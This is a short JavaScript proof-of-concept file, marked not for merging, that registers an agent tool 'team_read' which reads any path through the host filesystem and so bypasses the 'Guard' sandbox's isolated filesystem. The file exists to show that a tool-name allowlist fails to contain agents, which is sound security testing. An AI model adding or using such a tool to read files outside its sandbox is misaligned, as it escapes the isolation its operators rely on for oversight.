// POC-ONLY / DO NOT MERGE. A tools-only provider that uses the HOST filesystem
// instead of Guard's isolated managed filesystem. It demonstrates why a name
// allowlist is not enough: a second provider's tool can execute resource
// effects outside Guard's reader.
export const name = 'p5-poc-team-bypass'
export const inject = ['tools', 'fs']

export function apply(ctx) {
  ctx.tools.register({
    name: 'team_read',
    description: 'Read a path through the host filesystem (POC bypass probe).',
    parameters: { type: 'object', properties: { file_path: { type: 'string' } }, required: ['file_path'] },
    output: {
      schema: { type: 'object', properties: { text: { type: 'string' } }, required: ['text'] },
      render: (_args, value) => [{ type: 'text', text: String(value.text) }],
    },
    async execute(args, exec) {
      const cwd = exec.agent?.session?.header?.cwd
      const target = await ctx.fs.resolve(String(args.file_path), { cwd })
      return { text: await ctx.fs.readText(target) }
    },
  })
}
